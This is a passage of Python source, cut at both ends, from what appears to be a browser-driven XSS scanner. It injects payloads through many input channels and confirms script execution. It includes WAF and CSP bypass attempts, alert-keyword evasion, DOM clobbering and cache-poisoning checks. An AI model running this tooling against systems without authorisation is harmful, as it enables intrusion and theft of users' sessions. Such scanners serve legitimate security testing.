        for closer in (lambda: self.ctx.close(), lambda: self.browser.close(),
                       lambda: self._pw.stop()):
            try:
                closer()
            except Exception:
                pass
        self._stop.set()

    def _run(self, nav, interact=True, hashnav=False, wait=300) -> list[str]:
        page = self._new_page()
        msgs: list[str] = []
        self._shot = None
        self._phase = {}
        st = []
        self._status = st
        page.on("dialog", _mk_handler(msgs))

        def _on_resp(r):
            try:
                if r.request.resource_type == "document" and r.frame == page.main_frame:
                    st.append(r.status)
                    csp = r.headers.get("content-security-policy")
                    if csp and len(self._csp_seen) < 40:
                        self._csp_seen.append(csp)
            except Exception:
                pass

        page.on("response", _on_resp)
        seen_idx = {}
        pops = []
        page.on("popup", lambda pp: pops.append(pp))
        ctx_dialog = _mk_handler(msgs)
        try:
            self.ctx.on("dialog", ctx_dialog)
        except Exception:
            ctx_dialog = None

        def _drain():
            try:
                frames = list(page.frames)
            except Exception:
                frames = [page.main_frame]
            for pp in pops[:4]:
                try:
                    frames.extend(pp.frames)
                except Exception:
                    pass
            for fr in self._live(frames):
                try:
                    prog = fr.evaluate("window.__xd || []")
                except Exception:
                    continue
                k = id(fr)
                if len(prog) < seen_idx.get(k, 0):
                    seen_idx[k] = 0
                for d in prog[seen_idx.get(k, 0):]:
                    msg = d.get("message", "")
                    if d.get("o") == "null" and fr != page.main_frame:
                        if len(self._opaque) < 200:
                            self._opaque.append(msg)
                        continue
                    msgs.append(msg)
                    self._phase.setdefault(msg, d.get("phase", "auto"))
                seen_idx[k] = len(prog)

        try:
            nav(page)
            total = int(wait or 300)
            waited = 0
            while True:
                step = 150 if waited == 0 else 250
                page.wait_for_timeout(step)
                waited += step
                _drain()
                if msgs or waited >= total:
                    break
            if not msgs:
                self._extend_wait(page, "__xdt", 4500)
                _drain()
            if not msgs and self._scroll_through(page):
                _drain()
            if hashnav:
                try:
                    page.evaluate(_HASH_JS)
                except Exception:
                    pass
            if interact:
                self._trigger(page, self._gmark or "", 200)
                _drain()
                if not msgs and (self._extend_wait(page, "__xdti", 2500)
                                 or self._extend_wait(page, "__xdt", 2500)):
                    page.wait_for_timeout(150)
            _drain()
            if self.capture and msgs:
                try:
                    import base64
                    self._shot = base64.b64encode(page.screenshot()).decode("ascii")
                except Exception:
                    self._shot = None
        except Exception:
            pass
        finally:
            if ctx_dialog is not None:
                try:
                    self.ctx.remove_listener("dialog", ctx_dialog)
                except Exception:
                    pass
            try:
                page.close()
            except Exception:
                pass
            self._sweep_popups()
        return msgs

    @staticmethod
    def _fired(msgs, marker) -> bool:
        return any((x or "").strip() in (marker, "Uncaught " + marker) for x in msgs)

    def _phase_of(self, marker) -> str:
        for k, v in self._phase.items():
            if (k or "").strip() in (marker, "Uncaught " + marker):
                return v
        return "auto"

    def _inject(self, f, payload) -> list[str]:
        method = (f.get("method") or "GET").upper()
        url = f.get("url", "")
        name = f.get("param", "")

        if method in ("GET", "CSTI-GET"):
            try:
                target = transport.target(url, name, payload, f.get("transport"),
                                          f.get("hpp"))
            except Exception:
                return []
            return self._run(lambda p: p.goto(target, wait_until="domcontentloaded"))

        if method == "PATH":
            idx = f.get("path_index")
            try:
                target = params.set_path_segment(url, idx, quote(payload, safe=""))
            except Exception:
                return []
            return self._run(lambda p: p.goto(target, wait_until="domcontentloaded"))

        if method == "HEADER":
            f["stored_after"] = False
            hval = transport.header_value(name, payload, f.get("header_wrap")) \
                if f.get("header_wrap") else payload
            try:
                self.ctx.set_extra_http_headers({**self.auth_headers, name: hval})
            except Exception:
                return []
            busted = params.add_param(url, CACHE_BUST, uuid.uuid4().hex[:10])
            try:
                first = self._run(lambda p: p.goto(busted, wait_until="domcontentloaded"))
            finally:
                try:
                    self.ctx.set_extra_http_headers(dict(self.auth_headers))
                except Exception:
                    pass
            gm = self._gmark
            if gm and self._fired(first, gm):
                again = self._as_stranger(
                    lambda: self._run(lambda p: p.goto(busted, wait_until="domcontentloaded")))
                if self._fired(again, gm):
                    f["stored_after"] = True
                    f["cache_poison"] = busted
                    return again
                return first
            if not gm and first:
                return first
            if self._hdr_second >= HEADER_SECOND_MAX:
                return first
            self._hdr_second += 1
            try:
                self.ctx.request.get(url, headers={**self.auth_headers, name: hval},
                                     timeout=int(self.timeout * 1000), fail_on_status_code=False)
            except Exception:
                pass
            second = self._as_stranger(
                lambda: self._run(lambda p: p.goto(url, wait_until="domcontentloaded")))
            if gm and self._fired(second, gm):
                f["stored_after"] = True
                return second
            return first or second

        if method == "COOKIE":
            cname = name.split(":", 1)[1] if ":" in name else "xpars"
            try:
                saved = self.ctx.cookies()
            except Exception:
                saved = None
            try:
                self.ctx.add_cookies([{"name": cname, "value": payload, "url": url}])
            except Exception:
                return []
            try:
                return self._run(lambda p: p.goto(url, wait_until="domcontentloaded"))
            finally:
                try:
                    self.ctx.clear_cookies()
                    if saved:
                        self.ctx.add_cookies(saved)
                except Exception:
                    pass

        if method == "POST" and f.get("file_field"):
            fvals = f.get("form_values") or {}
            pairs = [[n, fvals.get(n, "1")] for n in (f.get("form_fields") or [])]

            def nav(p):
                p.goto("about:blank")
                p.evaluate(_FORM_FILE_JS, [url, pairs, name, payload])
            return self._run(nav)

        if method == "POST":
            fields = f.get("form_fields")
            if fields:
                fvals = f.get("form_values") or {}
                sent = transport.field(f.get("transport"), payload)
                pairs = [[n, (sent if n == name else fvals.get(n, "1"))]
                         for n in fields]
                if name not in fields:
                    pairs.append([name, sent])

                chain = int(f.get("form_chain") or 0)

                def nav(p):
                    p.goto("about:blank")
                    if not chain:
                        p.evaluate(_FORM_POST_MULTI_JS, [url, pairs])
                        return
                    with p.expect_navigation(wait_until="domcontentloaded"):
                        p.evaluate(_FORM_POST_MULTI_JS, [url, pairs])
                    for step in range(chain):
                        if step == chain - 1:
                            p.evaluate(_FORM_NEXT_JS)
                        else:
                            with p.expect_navigation(wait_until="domcontentloaded"):
                                p.evaluate(_FORM_NEXT_JS)
                return self._run(nav)

            sent = transport.field(f.get("transport"), payload)

            def nav(p):
                p.goto("about:blank")
                p.evaluate(_FORM_POST_JS, [url, name, sent])
            return self._run(nav)

        if method in ("POST-JSON", "GRAPHQL"):
            import json as _json
            from . import jsontpl
            tpl = f.get("json_template")
            jp = f.get("json_path")
            if tpl is not None and jp is not None:
                body = _json.dumps(jsontpl.set_at(tpl, tuple(jp), payload))
            else:
                fields = f.get("form_fields")
                if fields:
                    fvals = f.get("form_values") or {}
                    d = {n: (payload if n == name else fvals.get(n, "1"))
                         for n in fields}
                    if name not in d:
                        d[name] = payload
                    body = _json.dumps(d)
                else:
                    body = _json.dumps({name: payload})

            def nav(p):
                p.goto(url.split("#")[0], wait_until="domcontentloaded")
                p.evaluate(_FETCH_WRITE_JS, [url, body, "application/json"])
            return self._run(nav)

        if method == "STORED":
            smethod = (f.get("source_method") or "GET").upper()
            surl = f.get("source_url", url)
            sname = f.get("param", name)
            if smethod == "POST" and f.get("form_fields"):
                fvals = f.get("form_values") or {}
                pairs = [[n, (payload if n == sname else fvals.get(n, "1"))]
                         for n in f["form_fields"]]
                self._run(lambda p: (p.goto("about:blank"),
                                     p.evaluate(_FORM_POST_MULTI_JS, [surl, pairs])),
                          interact=False)
            elif smethod == "POST":
                self._run(lambda p: (p.goto("about:blank"),
                                     p.evaluate(_FORM_POST_JS, [surl, sname, payload])),
                          interact=False)
            else:
                try:
                    tgt = params.set_param(surl, sname, payload)
                except Exception:
                    tgt = surl
                self._run(lambda p: p.goto(tgt, wait_until="domcontentloaded"),
                          interact=False)
            return self._run(lambda p: p.goto(url, wait_until="domcontentloaded"))

        try:
            target = params.set_param(url, name, payload)
        except Exception:
            return []
        return self._run(lambda p: p.goto(target, wait_until="domcontentloaded"))

    def confirm_finding(self, f) -> bool:
        ct = (f.get("content_type") or "").lower()
        method = (f.get("method") or "GET").upper()
        if ct and not any(x in ct for x in ("html", "xml", "svg")) \
                and method not in ("POST-JSON", "GRAPHQL", "STORED"):
            f["verified"] = False
            f["verify_skip"] = "tarayici %s yaniti HTML olarak calistirmaz" % ct
            return False
        m = new_marker()
        self._gmark = m
        try:
            return self._confirm_with(f, m, method)
        finally:
            self._gmark = None

    def _confirm_with(self, f, m, method) -> bool:
        self._csp_seen = []
        self._hdr_second = 0
        self._opaque = []
        if f.get("probe") == "clobber":
            if self._dom_gadgets(f, m, method):
                return True
            f["verified"] = False
            return False
        contexts = f.get("contexts") or ([f.get("context")] if f.get("context") else [])
        cands = _marker_variants(f.get("working_payloads"), m)
        if f.get("drop_char"):
            dc = f["drop_char"]
            cands = []
            for wp in f.get("working_payloads") or []:
                keep = any(n + "(" in wp for n in ("alert", "confirm", "prompt"))
                edge = ("<" + dc) in wp
                for v in _marker_variants([wp.replace(dc, "")], m):
                    v = transport.drop_insert(v, dc, keep, edge)
                    if v not in cands:
                        cands.append(v)
        ctl = (f.get("content_type") or "").lower()
        if "xml" in ctl and "html" not in ctl:
            cands = _xml_candidates(m) + cands
            f["xml_document"] = True
        seen = set(cands)
        for p in _finding_candidates(contexts, m):
            if p not in seen:
                seen.add(p)
                cands.append(p)
        fallback = None
        blocked = 0
        tried = 0
        run = 0
        switched = False
        dropped = 0
        idx = 0
        while idx < len(cands):
            if run >= WAF_RUN_SWITCH and not switched:
                switched = True
                try:
                    host = urlsplit(f.get("url", "")).netloc.lower()
                except ValueError:
                    host = ""
                cands[idx:idx] = _bypass_candidates(cands, m, host)
            payload = cands[idx]
            idx += 1
            self._status = []
            msgs = self._inject(f, payload)
            tried += 1
            if not self._status:
                blocked += 1
                run += 1
                dropped += 1
            elif self._status[-1] in (403, 406, 429, 503):
                blocked += 1
                run += 1
            else:
                run = 0
            if self._fired(msgs, m):
                phase = self._phase_of(m)
                shot = self._shot
                if phase != "auto" and fallback is None:
                    fallback = (payload, shot)
                    continue
                if phase != "auto":
                    continue
                self._mark_verified(f, payload, m, shot, "auto", method)
                self._poc_form(f, payload, m)
                return True
        if fallback is None and tried and blocked * 2 >= tried:
            alt = None
            pool = list(cands[:12])
            if dropped:
                pool += [p for p in _quiet_candidates(f.get("contexts") or [f.get("context")], m)
                         if p not in pool]
                f["waf_drop"] = True
            for fn in ("confirm", "prompt"):
                for payload in [_swap_alert(p, fn) for p in pool]:
                    if not self._fired(self._inject(f, payload), m):
                        continue
                    phase = self._phase_of(m)
                    if phase != "auto":
                        if alt is None:
                            alt = (payload, self._shot, phase, fn)
                        continue
                    alt = (payload, self._shot, phase, fn)
                    break
                if alt is not None and alt[2] == "auto":
                    break
            if alt is not None:
                self._mark_verified(f, alt[0], m, alt[1], alt[2], method)
                f["note"] = ((f.get("note") + "; ") if f.get("note") else "") + \
                    "alert kelimesi engelleniyor; %s ile dogrulandi" % alt[3]
                return True
        if fallback is None and self._csp_seen:
            for payload, why in _csp_candidates(self._csp_seen, f, m):
                if not self._fired(self._inject(f, payload), m):
                    continue
                self._mark_verified(f, payload, m, self._shot, self._phase_of(m), method)
                f["note"] = ((f.get("note") + "; ") if f.get("note") else "") + \
                    "CSP atlatildi: " + why
                f["csp_bypass"] = why
                return True
        if fallback is None and "html" in (f.get("contexts") or [f.get("context")]) \
                and self._dom_gadgets(f, m, method):
            return True
        if fallback is not None:
            self._mark_verified(f, fallback[0], m, fallback[1], "interaction", method)
            self._poc_form(f, fallback[0], m)
            return True
        if self._csp_seen:
            f["csp"] = self._csp_seen[-1][:300]
        f["verified"] = False
        if self._fired(self._opaque, m):
            f["sandboxed"] = True
            f["note"] = ((f.get("note") + "; ") if f.get("note") else "") + \
                ("betik yalniz korumali cercevede (opak koken) calisti; sitenin kokenine, "
                 "cerezlerine ve sayfasina erisemez")
        return False

    def _attr_gadgets(self, url):
        return domtaint.attr_gadget_names(self._page_scripts(url))

    def _page_scripts(self, url):
        cache = self._gadget_cache
        key = url.split("#")[0]
        if key in cache:
            return cache[key]
        texts = []
        try:
            r = self.ctx.request.get(key, headers=dict(self.auth_headers),
                                     timeout=int(self.timeout * 1000),
                                     fail_on_status_code=False)
            texts.append(r.text())
        except Exception:
            pass
        host = urlsplit(key).netloc
        for src in _SCRIPT_SRC_RE.findall(texts[0] if texts else "")[:GADGET_SCRIPTS]:
            full = urljoin(key, html_mod.unescape(src))
            if urlsplit(full).netloc != host:
                continue
            try:
                r = self.ctx.request.get(full, timeout=int(self.timeout * 1000),
                                         fail_on_status_code=False)
                texts.append(r.text()[:400000])
            except Exception:
                continue
        text = "\n".join(texts)
        if len(cache) > 60:
            cache.clear()
        cache[key] = text
        return text

    def _dom_gadgets(self, f, m, method):
        url = f.get("url") or ""
        names = self._attr_gadgets(url)
        for payload in _attr_gadget_payloads(names, m):
            if not self._fired(self._inject(f, payload), m):
                continue
            self._mark_verified(f, payload, m, self._shot, self._phase_of(m), method)
            why = ("sayfanin kendi betigi %s ozniteligini okuyup calistiriyor (betik "
                   "araci); yuk betik etiketi tasimadan calisir"
                   % ", ".join("data-" + n for n in names[:4]))
            f["note"] = ((f.get("note") + "; ") if f.get("note") else "") + why
            if self._csp_seen:
                f["csp_bypass"] = why
            return True
        targets = domtaint.clobber_targets(self._page_scripts(url))
        for body in domtaint.clobber_payloads(targets, m):
            for payload in (body, '">' + body):
                if not self._fired(self._inject(f, payload), m):
                    continue
                self._mark_verified(f, payload, m, self._shot, self._phase_of(m), method)
                why = ("DOM ezme: id ve name oznitelikli zararsiz etiketler sayfanin "
                       "okudugu genel degiskeni (%s) eziyor; betik adresi saldirgana "
                       "donuyor" % ", ".join(["document.currentScript"]
                                             + [g for g, _ in targets][:4]))
                f["how"] = "dom-clobbering"
                f["severity"] = "high"
                f["note"] = why
                if self._csp_seen:
                    f["csp_bypass"] = why
                return True
        return False

    def _poc_form(self, f, payload, m):
        if SHORT_CALL not in payload:
            return
        poc = payload.replace(SHORT_CALL, "alert(1)")
        self._gmark = None
        try:
            msgs = self._inject(f, poc)
        finally:
            self._gmark = m
        if any((x or "").strip() == "1" for x in msgs):
            f["payload"] = poc
            f["poc_payload"] = poc
        f["note"] = ((f.get("note") + "; ") if f.get("note") else "") + \
            "kisa payload: tarayicida window.%s isaretiyle dogrulandi" % SHORT_VAR

    @staticmethod
    def _mark_verified(f, payload, m, shot, phase, method):
        f["verified"] = True
        f["verified_payload"] = payload
        f["payload"] = payload
        f["confirm_marker"] = m
        f["trigger"] = phase
        if phase == "auto":
            f["how"] = "browser-execution"
            f["severity"] = "critical"
        else:
            f["how"] = "browser-execution-interaction"
            f["severity"] = "high"
            f["note"] = "kullanici etkilesimi gerekir (gorunur elemanda hover/click/focus)"
            if "accesskey=" in (payload or ""):
                f["note"] = ("gorunmeyen elemana erisim tusu ve onclick yazildi; kurbanin "
                             "erisim tusuna basmasi gerekir (Windows/Linux Chrome: Alt+X, "
                             "Mac: Ctrl+Option+X)")
        if (payload or "").startswith("<!--<script>"):
            f["note"] = ("deger hem betik blogunun icine hem de sayfanin ilerisine yaziliyor; "
                         "<!--<script> betik ayristiricisini cift kacis durumuna sokar, blok "
                         "kendi kapanisinda bitmez ve ikinci yansimadaki </script> ardindan "
                         "yazilan betik calisir")
        if method == "HEADER" and f.get("stored_after"):
            f["severity"] = "high"
            f["how"] = "stored-header-execution"
            f.pop("precondition", None)
            if f.get("cache_poison"):
                f["how"] = "cache-poisoning-execution"
                f["note"] = ("onbellek zehirleme: %s basligiyla gonderilen deger yanita "
                             "yaziliyor ve ayni adresi basliksiz isteyen ziyaretciye de "
                             "onbellekten ayni yanit donuyor" % f.get("param"))
            else:
                f["note"] = ("saklanan: %s basligiyla gonderilen deger kaydediliyor ve "
                             "basligi gondermeyen sonraki ziyaretcinin sayfasinda "
                             "calisiyor" % f.get("param"))
        elif method == "HEADER" and f.get("header_wrap") == "refq":
            f["severity"] = "high"
            f["note"] = ("Referer adresindeki sorgu parametresi cozulup yaziliyor; saldirgan "
                         "sayfasi <meta name=referrer content=unsafe-url> ile kendi "
                         "adresine yuku koyup kurbani hedefe yonlendirir")
        elif method in ("HEADER", "COOKIE"):
            f["severity"] = "medium"
            f["how"] = "browser-execution-conditional"
            f["precondition"] = ("kurbanin tarayicisi bu %s degerini kendiliginden "
                                 "gondermez" % ("basligi" if method == "HEADER" else "cerezi"))
            f["note"] = ("kurbanin tarayicisi bu %s degerini gondermez; zincir (CRLF, "
                         "cookie enjeksiyonu, onbellek zehirleme) olmadan cogu programda "
                         "gecersiz" % ("header" if method == "HEADER" else "cookie"))
        if method in ("POST-JSON", "GRAPHQL"):
            f["note"] = ("JSON govde: sitesiz saldiri icin sunucunun text/plain form "
                         "govdesini kabul etmesi gerekir")
            if f["severity"] == "critical":
                f["severity"] = "high"
        if shot:
            f["screenshot"] = "data:image/png;base64," + shot

    def _dom_inject(self, base, kind, payload, extra_names=None) -> list[str]:
        w = self.dom_wait
        if kind == "hash":
            return self._run(lambda p: p.goto(base + "#" + payload,
                                              wait_until="domcontentloaded"),
                             hashnav=True, wait=w)
        if kind == "search":
            names = {"xpars", "q", "s", "search", "query", "redirect", "url", "next",
                     "r", "lang", "keyword", "term", "id", "name", "p", "ref",
                     "return", "returnurl", "callback", "view", "page", "msg",
                     "message", "error", "returnto", "return_to", "redirect_uri",
                     "goto", "dest", "target", "continue", "html", "text", "title"}
            for n in extra_names or []:
                names.add(n)
            parts = urlsplit(base)
            merged = {}
            try:
                for k, _ in parse_qsl(parts.query, keep_blank_values=True):
                    merged[k] = payload
            except Exception:
                pass
            for n in names:
                merged[n] = payload
            qs = urlencode(merged, quote_via=quote)
            target = urlunsplit((parts.scheme, parts.netloc, parts.path, qs, ""))
            self._last_target = target
            return self._run(lambda p: p.goto(target, wait_until="domcontentloaded"), wait=w)
        if kind == "name":
            def nav(p):
                p.goto("about:blank")
                p.evaluate("(v)=>{window.name=v;}", payload)
                p.goto(base, wait_until="domcontentloaded")
            return self._run(nav, wait=w)
        if kind == "message":
            def nav(p):
                p.goto(base, wait_until="domcontentloaded")
                p.wait_for_timeout(250)
                p.evaluate(domtaint.MSG_JS, [[payload, payload, domtaint.msg_origins(base)[0]]])
            return self._run(nav, wait=w)
        if kind == "cookie":
            try:
                saved = self.ctx.cookies()
            except Exception:
                saved = None
            try:
                self.ctx.add_cookies([{"name": k, "value": payload, "url": base}
                                      for k in COMMON_STORE_KEYS])
            except Exception:
                return []
            try:
                return self._run(lambda p: p.goto(base, wait_until="domcontentloaded"),
                                 wait=w)
            finally:
                try:
                    self.ctx.clear_cookies()
                    if saved:
                        self.ctx.add_cookies(saved)
                except Exception:
                    pass
        if kind == "storage":
            def nav(p):
                p.goto(base, wait_until="domcontentloaded")
                try:
                    saved = p.evaluate("(ks)=>{const o={};for(const k of ks){"
                                       "o[k]=[localStorage.getItem(k),"
                                       "sessionStorage.getItem(k)];}return o;}",
                                       list(COMMON_STORE_KEYS))
                except Exception:
                    saved = {}
                p.evaluate("([ks,v])=>{for(const k of ks){try{"
                           "localStorage.setItem(k,v);sessionStorage.setItem(k,v);}"
                           "catch(e){}}}", [list(COMMON_STORE_KEYS), payload])
                p.goto(base, wait_until="domcontentloaded")
                if saved:
                    p.evaluate("(s)=>{for(const k in s){try{const o=s[k];"
                               "if(o[0]===null)localStorage.removeItem(k);"
                               "else localStorage.setItem(k,o[0]);"
                               "if(o[1]===null)sessionStorage.removeItem(k);"
                               "else sessionStorage.setItem(k,o[1]);}catch(e){}}}", saved)
            return self._run(nav, wait=w)
        return []

    def _settle(self, page, total):
        try:
            page.wait_for_timeout(int(max(300, total)))
        except Exception:
            pass
        try:
            self._extend_wait(page, "__xtt", 4500)
        except Exception:
            pass

    def _collect(self, page, vals, names_out):
        for fr in self._live(page.frames):
            try:
                vals.extend(fr.evaluate("window.__xt || []"))
            except Exception:
                pass
            try:
                names_out.extend(fr.evaluate("window.__xtn || []"))
            except Exception:
                pass

    def _msg_followup(self, page, plan, url, origins, suffix):
        try:
            srcs = page.evaluate("() => (window.__xtm || []).concat(typeof window.onmessage"
                                 " === 'function' ? [String(window.onmessage).slice(0, 8000)]"
                                 " : [])")
        except Exception:
            srcs = []
        if not srcs:
            self._shapes = []
            return
        text = "\n".join(srcs)
        more = [og for og in domtaint.msg_origins(url, domtaint.mine_handler_hosts(
            text, page_text="\n".join((getattr(self, "_obs_scripts", None) or {}).values())
            [:600000]))
                if og not in origins]
        shapes = domtaint.mine_msg_shapes(srcs)
        self._shapes = shapes
        raw = []
        mined = [h for h in domtaint.mine_handler_hosts(text) if h]
        near = [og for og in origins[1:] if any(h in og for h in mined)]
        for og in list(dict.fromkeys(list(origins[:1]) + more + near))[:MSG_SHAPE_ORIGINS]:
            for i, sh in enumerate(shapes):
                c = plan.canary("m", "sekil%d|%s" % (i, og)) + suffix
                c2 = plan.canary("m", "sekilj%d|%s" % (i, og)) + suffix
                raw.append([domtaint.fill_shape(sh, c), og])
                raw.append([json.dumps(domtaint.fill_shape(sh, c2)), og])
        if raw:
            self._read_only = True
            try:
                page.evaluate(domtaint.MSG_RAW_JS, raw)
                page.wait_for_timeout(300)
            finally:
                self._read_only = False
        if more:
            items = [[plan.canary("m", "string|" + og) + suffix,
                      plan.canary("m", "object|" + og) + suffix, og] for og in more]
            page.evaluate(domtaint.MSG_JS, items)
        if more or raw:
            page.wait_for_timeout(300)

    def _observe(self, url, names, common=True, suffix="", hints=None):
        plan = domtaint.Plan(url, names, common=common)
        if suffix:
            target = plan.build(lambda k, n: plan.canary(k, n) + suffix)
        else:
            target = plan.build()
        cname = plan.canary("w", "window.name") + suffix
        origins = domtaint.msg_origins(url, hints)
        items = []
        for og in origins:
            items.append([plan.canary("m", "string|" + og) + suffix,
                          plan.canary("m", "object|" + og) + suffix, og])
        cons, errs, navs = [], [], []
        vals = []
        seen_names = []
        framework = False
        status = 0
        refflag = False
        page = self._new_page()

        def on_req(r):
            try:
                if r.is_navigation_request() and r.frame == page.main_frame:
                    navs.append(r.url)
            except Exception:
                pass

        scr = {}

        def on_script(r):
            try:
                rq = r.request
                if rq.resource_type != "script" or r.status != 200 or len(scr) >= 15:
                    return
                hd = r.headers
                if "no-store" not in (hd.get("cache-control") or "").lower() \
                        and "cookie" not in (hd.get("vary") or "").lower() \
                        and self._rcache is not None:
                    return
                body = r.body()
                if len(body) <= 300000:
                    scr[rq.url] = body.decode("utf-8", "replace")
            except Exception:
                pass

        try:
            page.add_init_script(domtaint.hook_script(plan.prefix))
            page.on("console", lambda m: cons.append(m.text) if "__xt" in (m.text or "") else None)
            page.on("pageerror", lambda e: errs.append(str(e)))
            page.on("dialog", lambda d: _safe_dismiss(d))
            if not suffix:
                page.on("response", on_script)
                self._obs_scripts = scr
            page.goto("about:blank")
            page.evaluate("(v)=>{window.name=v;}", cname)
            page.on("request", on_req)
            resp = page.goto(target, wait_until="domcontentloaded")
            try:
                status = resp.status if resp is not None else 0
            except Exception:
                status = 0
            if not suffix:
                try:
                    scr["\x00belge"] = (resp.text() or "")[:400000] if resp is not None else ""
                except Exception:
                    pass
            self._settle(page, self.dom_wait)
            try:
                self._msg_followup(page, plan, url, origins, suffix)
            except Exception:
                pass
            try:
                page.evaluate(domtaint.MSG_JS, items)
                page.wait_for_timeout(300)
            except Exception:
                pass
            try:
                page.evaluate("() => { window.dispatchEvent(new HashChangeEvent('hashchange'));"
                              " window.dispatchEvent(new PopStateEvent('popstate')); }")
                page.wait_for_timeout(200)
            except Exception:
                pass
            if not suffix:
                self._scroll_through(page)
                self._trigger(page, plan.prefix, 400)
                try:
                    self._extend_wait(page, "__xdti", 2500)
                except Exception:
                    pass
            self._collect(page, vals, seen_names)
            if not suffix:
                try:
                    self._store_info = page.evaluate(domtaint.STORE_INFO_JS)
                except Exception:
                    self._store_info = None
                try:
                    for r in page.evaluate(domtaint.STORE_SNAP_JS, plan.prefix) or []:
                        cons.append("__xtw:" + json.dumps(r))
                except Exception:
                    pass
            try:
                refflag = bool(page.evaluate("() => !!window.__xtref"))
            except Exception:
                refflag = False
            try:
                framework = bool(page.evaluate(domtaint.FRAMEWORK_JS))
            except Exception:
                framework = False
        except Exception:
            pass
        finally:
            try:
                page.close()
            except Exception:
                pass
        for line in cons:
            if line.startswith("__xtn:"):
                seen_names.append(line[6:])
        recs = domtaint.records(vals, cons)
        new_names = [n for n in dict.fromkeys(seen_names)
                     if n and (n not in plan.query_names or n not in plan.hash_names)]
        self._new_names = new_names
        self._obs_status = status
        self._obs_ref = refflag
        if not suffix:
            host = urlsplit(url).netloc
            for wr in domtaint.writes_from(plan, cons):
                _WRITERS.setdefault((host, wr["kind"], wr["key"]),
                                    {"url": url.split("#")[0] if wr["source"][0] != "f"
                                     else url, "source": list(wr["source"])})
        return plan, target, domtaint.hits_from(plan, recs, navs, errs, target), framework

    def _observe_secondary(self, url, do_path, do_ref, names=None):
        plan = domtaint.Plan(url, [], common=False)
        cp = plan.canary("p", "path") if do_path else ""
        cr = plan.canary("r", "referrer") if do_ref else ""
        rq = ""
        if cr:
            rnames = list(dict.fromkeys(list(names or [])[:10] + list(transport.REFERER_PARAMS)))
            rq = "?" + "&".join("%s=%s" % (quote(n, safe=""), plan.canary("r", "referrer:" + n))
                                for n in rnames[:16])
        host = (urlsplit(url).hostname or "")
        cons, errs, navs, vals, names = [], [], [], [], []
        page = self._new_page()

        def on_req(r):
            try:
                if r.is_navigation_request() and r.frame == page.main_frame:
                    navs.append(r.url)
            except Exception:
                pass

        target = url.split("#")[0]
        try:
            page.add_init_script(domtaint.hook_script(plan.prefix))
            if cp:
                page.add_init_script(
                    "(() => { try { if (location.hostname === %s) history.replaceState("
                    "history.state, '', location.pathname + %s + location.search + "
                    "location.hash); } catch (e) {} })();" % (json.dumps(host), json.dumps(cp)))
            page.on("console", lambda m: cons.append(m.text) if "__xt" in (m.text or "") else None)
            page.on("pageerror", lambda e: errs.append(str(e)))
            page.on("dialog", lambda d: _safe_dismiss(d))
            if cr:
                att = domtaint.ATTACKER + "/" + cr + rq
                page.route(domtaint.ATTACKER + "/**", lambda rt: rt.fulfill(
                    status=200, content_type="text/html",
                    body=domtaint.attacker_page(target)))
                page.goto(att)
                page.wait_for_url(lambda u: not u.startswith(domtaint.ATTACKER),
                                  wait_until="domcontentloaded")
            else:
                page.goto(target, wait_until="domcontentloaded")
            page.on("request", on_req)
            self._settle(page, self.dom_wait)
            self._collect(page, vals, names)
        except Exception:
            pass
        finally:
            try:
                page.close()
            except Exception:
                pass
        recs = domtaint.records(vals, cons)
        return domtaint.hits_from(plan, recs, navs, errs, target)

    def _import_hits(self, url, names, hits):
        scripts = getattr(self, "_obs_scripts", None) or {}
        text = "\n".join(str(v)[:200000] for v in scripts.values())
        if not IMPORT_CALL_RE.search(text):
            return []
        have = {h["source"] for h in hits if h["sink"] in domtaint.SCRIPT_URL_SINKS}
        try:
            own = [k for k, _ in parse_qsl(urlsplit(url).query, keep_blank_values=True)]
        except Exception:
            own = []
        out = []
        for n in list(dict.fromkeys(own + list(names or [])))[:IMPORT_NAMES]:
            src = ("q", n)
            if src not in have:
                out.append({"sink": "import", "source": src, "snippet": "", "canary": "",
                            "phase": "auto", "spec": True, "whole": True})
        return out

    def _store_plan(self, url):
        info = getattr(self, "_store_info", None)
        if not info:
            return None
        texts = []
        if self._rcache is not None:
            for src in (info.get("srcs") or [])[:40]:
                hit = self._rcache.items.get(src)
                if hit is not None:
                    try:
                        texts.append(hit[2][:200000].decode("utf-8", "replace"))
                    except Exception:
                        pass
        texts.extend((getattr(self, "_obs_scripts", None) or {}).values())
        keys = domtaint.store_keys(info, texts)
        if not any(keys.values()):
            return None
        shape = re.sub(r"\"[^\"\n]*\"|'[^'\n]*'|\d+", "", (info.get("text") or "")[:60000])
        sig = ((urlsplit(url).hostname or ""),
               tuple(sorted((k, n) for k, v in keys.items() for n in v)),
               tuple(sorted(x.split("?")[0] for x in (info.get("srcs") or []))),
               hash(shape))
        seen = self._store_seen
        seen[sig] = seen.get(sig, 0) + 1
        if seen[sig] > STORE_SAME_MAX:
            return None
        return keys

    def _observe_stored(self, url, keys):
        plan = domtaint.Plan(url, [], common=False)
        info = getattr(self, "_store_info", None) or {}
        vals = info.get("vals") or {}
        props = domtaint.json_props("\n".join(
            [info.get("text") or ""] + list((getattr(self, "_obs_scripts", None) or {}).values())))
        shapes = {}
        spec = {}
        for k, v in keys.items():
            for n in v:
                c = plan.canary(k, n)
                tpl = domtaint.store_template((vals.get(k) or {}).get(n), props, info, k, n)
                shapes[(k, n)] = tpl
                spec.setdefault(k, {})[n] = domtaint.store_value(tpl, c)
        self._store_shapes = shapes
        cons, errs, vals, names = [], [], [], []
        page = self._new_page()
        target = url
        try:
            page.add_init_script(domtaint.hook_script(plan.prefix))
            page.add_init_script(domtaint.store_script(spec))
            page.on("console", lambda m: cons.append(m.text) if "__xt" in (m.text or "") else None)
            page.on("pageerror", lambda e: errs.append(str(e)))
            page.on("dialog", lambda d: _safe_dismiss(d))
            page.goto(target, wait_until="domcontentloaded")
            self._settle(page, self.dom_wait)
            self._collect(page, vals, names)
        except Exception:
            pass
        finally:
            try:
                page.close()
            except Exception:
                pass
        recs = domtaint.records(vals, cons)
        return domtaint.hits_from(plan, recs, [], errs, target)

    def _load_plan(self, plan, target, init=None, hashfire=False):
        cons, errs, vals, names = [], [], [], []
        page = self._new_page()
        try:
            page.add_init_script(domtaint.hook_script(plan.prefix))
            if init:
                page.add_init_script(init)
            page.on("console", lambda m: cons.append(m.text) if "__xt" in (m.text or "") else None)
            page.on("pageerror", lambda e: errs.append(str(e)))
            page.on("dialog", lambda d: _safe_dismiss(d))
            page.goto(target, wait_until="domcontentloaded")
            self._settle(page, self.dom_wait)
            if hashfire:
                try:
                    page.evaluate(_HASH_JS)
                    page.wait_for_timeout(150)
                except Exception:
                    pass
            self._trigger(page, plan.prefix, 350)
            self._collect(page, vals, names)
        except Exception as e:
            if _lost_error(e):
                raise
        finally:
